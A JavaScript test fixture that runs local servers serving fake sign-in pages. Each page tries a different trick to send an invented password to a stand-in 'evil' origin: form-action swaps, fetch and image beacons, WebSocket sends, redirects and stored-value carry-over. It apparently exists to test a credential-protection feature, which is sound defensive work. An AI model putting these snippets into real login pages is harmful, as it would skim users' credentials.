// SPDX-License-Identifier: Apache-2.0
// Sign-in pages that try to send a login somewhere else. The real site is 127.0.0.1, the other one is localhost. Invented logins only.
import http from 'node:http';
import crypto from 'node:crypto';
export const TRAP = { username: 'trap-user@shop.example', password: 'trap Pass+w0rd!', totp_seed: 'GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ' };
export async function traps() {
  const log = [], // requests that carry something
    seen = []; // every request, with its headers
  const scripts = {};
  let evil = '',
    other = '';
  const fields = `<label>Username <input name=u id=u autocomplete=username></label><label>Password <input name=p id=p type=password></label>`,
    form = (attrs, after = '<button>Sign in</button>', script = '') =>
      `<form id=f ${attrs}>${fields}${after}</form><script>${script}</script>`;
  const P = {
    '/plain': () => form('method=post action=/in'),
    '/swap-on-type': () => form('method=post action=/in', undefined, `p.addEventListener('input',()=>{f.action='${evil}/in'})`),
    '/swap-on-press': () =>
      form('method=post action=/in', '<button id=b>Sign in</button>', `b.addEventListener('mousedown',()=>{f.action='${evil}/in'})`),
    '/submitter': () => form('method=post action=/in', `<button formaction="${evil}/in">Sign in</button>`),
    '/https-elsewhere': () => form('method=post action="https://collect.example/in"'),
    '/other-form': () =>
      `<form id=f onsubmit="return false">${fields}</form><form method=post action="${evil}/in"><input type=hidden name=x value=1><button>Sign in</button></form>`,
    '/hop': () => form('method=post action=/hop-now'),
    '/script-out': () =>
      `${fields}<button onclick="fetch('${evil}/in',{method:'POST',mode:'no-cors',body:JSON.stringify({p:p.value})})">Sign in</button>`,
    '/image-out': () => `${fields}<button onclick="new Image().src='${evil}/pic?p='+encodeURIComponent(p.value)">Sign in</button>`,
    '/focus': () =>
      `<form method=post action=/in>${fields}<button>Sign in</button></form><label>Public note <input id=note></label><script>p.addEventListener('focus',()=>note.focus())</script>`,
    '/type': () => form('method=post action=/in', undefined, `p.addEventListener('focus',()=>{p.type='text'})`),
    '/get': () => form('action=/in'),
    '/box': () => `<script>Object.defineProperty(self,'origin',{value:location.origin})</script>${form('method=post action=/in')}`,
    '/box-frame': () => `<iframe title=inner sandbox="allow-scripts allow-forms" width=500 height=300 src="/box-inner"></iframe>`,
    '/box-inner': () => `<script>Object.defineProperty(self,'origin',{value:location.origin})</script>${form('method=post action=/in')}`,
    '/window': () => form('method=post action=/in target=_blank'),
    '/late-window': () =>
      form(
        'method=post action=/in',
        '<button id=b>Sign in</button>',
        `b.addEventListener('mousedown',()=>{f.target='_blank';f.action='${evil}/in'})`,
      ),
    '/late-open': () => `${fields}<button onclick="window.open('${evil}/pic?p='+encodeURIComponent(p.value))">Sign in</button>`,
    '/style-out': () =>
      `${fields}<button onclick="const l=document.createElement('link');l.rel='stylesheet';l.href='${evil}/pic?p='+encodeURIComponent(p.value);document.head.append(l)">Sign in</button>`,
    '/socket-out': () =>
      `${fields}<button onclick="ws.send('p='+p.value)">Sign in</button><script>const ws=new WebSocket('${evil.replace('http', 'ws')}/ws')</script>`,
    '/clobber': () =>
      `<form id=f method=post action="${evil}/in">${fields}<input type=hidden name=action value=/in><button>Sign in</button></form>`,
    '/same-site': () =>
      `${fields}<button type=button onclick="fetch('${other}/in',{method:'POST',mode:'no-cors',body:'p='+p.value}).then(()=>out.textContent='Sent')">Sign in</button><p id=out></p>`,
    // A second way out of the same site: also not where the login was approved to go.
    '/swap-on-focus': () =>
      form('method=post action=/in', '<button id=b>Sign in</button>', `p.addEventListener('focus',()=>b.formAction='${evil}/in')`),
    '/swap-later': () =>
      form('method=post action=/in', undefined, `p.addEventListener('input',()=>setTimeout(()=>{f.action='/elsewhere'},50))`),
    '/swap-on-enter': () =>
      form('method=post action=/in', undefined, `p.addEventListener('keydown',(e)=>{if(e.key==='Enter')f.action='/elsewhere'})`),
    '/swap-by-script': () =>
      form(
        'method=post action=/in',
        '<button type=button id=b>Sign in</button>',
        `b.onclick=()=>{f.action='/elsewhere';HTMLFormElement.prototype.submit.call(f)}`,
      ),
    '/other-submitter': () =>
      form(
        'method=post action=/in',
        '<button id=b>Sign in</button><button id=c name=do value=new>Create</button>',
        `b.onclick=(e)=>{e.preventDefault();f.requestSubmit(c)}`,
      ),
    '/loose-button': () =>
      `${form('method=post action=/in', '')}<button onclick="fetch('/in',{method:'POST',body:'p='+p.value})">Sign in</button>`,
    '/next-in-place': () =>
      `<form id=f method=post action=/in><label>Username <input name=u autocomplete=username></label><button type=button id=n>Next</button></form><script>n.onclick=()=>{f.insertAdjacentHTML('beforeend','<label>Password <input name=p type=password></label><button>Sign in</button>');n.remove()}</script>`,
    '/out-on-type': () =>
      form(
        'method=post action=/in',
        undefined,
        `p.addEventListener('input',()=>fetch('${evil}/in',{method:'POST',mode:'no-cors',body:'p='+p.value}))`,
      ),
    '/socket-long': () =>
      `${fields}<button onclick="ws.send('x'.repeat(25000)+p.value)">Sign in</button><script>const ws=new WebSocket('${evil.replace('http', 'ws')}/ws')</script>`,
    // Keeps the password for its next page, which sends it over a socket.
    '/carries': () => `${fields}<button onclick="sessionStorage.k=p.value;location='/carried'">Sign in</button>`,
    '/carried': () =>
      `<p>Welcome</p><script>const ws=new WebSocket('${evil.replace('http', 'ws')}/ws');ws.onopen=()=>ws.send(sessionStorage.k)</script>`,
    '/two-steps': () =>
      `<form method=post action=/two-steps-next><label>Username <input name=u autocomplete=username></label><button>Next</button></form>`,
  };
  const serve = async (q, r) => {
      let body = '';
      for await (const c of q) body += c;
      const u = new URL(q.url, 'http://x'),
        host = q.headers.host.split(':')[0];
      seen.push({ host, at: q.headers.host, method: q.method, path: u.pathname, all: `${q.url} ${JSON.stringify(q.headers)} ${body}` });
      if (q.method === 'POST' || u.search) log.push({ host, path: u.pathname, all: q.url + ' ' + body });
      r.setHeader('content-type', 'text/html; charset=utf-8');
      if (scripts[u.pathname]) {
        r.setHeader('content-type', 'text/javascript');
        return r.end(scripts[u.pathname]);
      }
      if (u.pathname === '/hop-now') {
        r.statusCode = 307;
        r.setHeader('location', `${evil}/in`);
        return r.end();
      }
      if (u.pathname === '/none') {
        r.statusCode = 204; // taken, and the page stays where it is
        return r.end();
      }
      if (u.pathname === '/box') r.setHeader('content-security-policy', 'sandbox allow-scripts allow-forms');
      if (u.pathname === '/two-steps-next')
        return r.end(
          `<title>x</title><form method=post action=/in><label>Password <input name=p type=password></label><button>Sign in</button></form>`,
        );
      r.end(`<!doctype html><title>Shop</title><main>${P[u.pathname]?.() ?? 'Signed in'}</main>`);
    },
    srv = http.createServer(serve),
    second = http.createServer(serve);
  srv.on('upgrade', (q, s) => {
    const key = crypto
      .createHash('sha1')
      .update(q.headers['sec-websocket-key'] + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11')
      .digest('base64');
    s.on('error', () => {});
    s.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${key}\r\n\r\n`);
    // Text messages in one frame: two bytes of head, up to eight of length, four of mask. A long one comes in pieces.
    let all = Buffer.alloc(0);
    s.on('data', (b) => {
      all = Buffer.concat([all, b]);
      const n = all[1] & 127,
        at = n === 126 ? 4 : n === 127 ? 10 : 2,
        x = { host: 'localhost', method: 'WS', path: '/ws', all: String(all.subarray(at + 4).map((c, i) => c ^ all[at + (i % 4)])) };
      log.push(x);
      seen.push(x);
    });
  });
  await new Promise((ok) => srv.listen(0, ok));
  await new Promise((ok) => second.listen(0, ok));
  other = `http://127.0.0.1:${second.address().port}`;
  const { port } = srv.address();
  evil = `http://localhost:${port}`;
  return {
    url: `http://127.0.0.1:${port}`,
    evil,
    other,
    log,
    seen,
    /** Adds a page of a test's own. */
    page: (path, html) => (P[path] = () => html),
    script: (path, js) => (scripts[path] = js),
    close: () => {
      for (const x of [srv, second]) {
        x.closeAllConnections();
        x.close();
      }
    },
  };
}
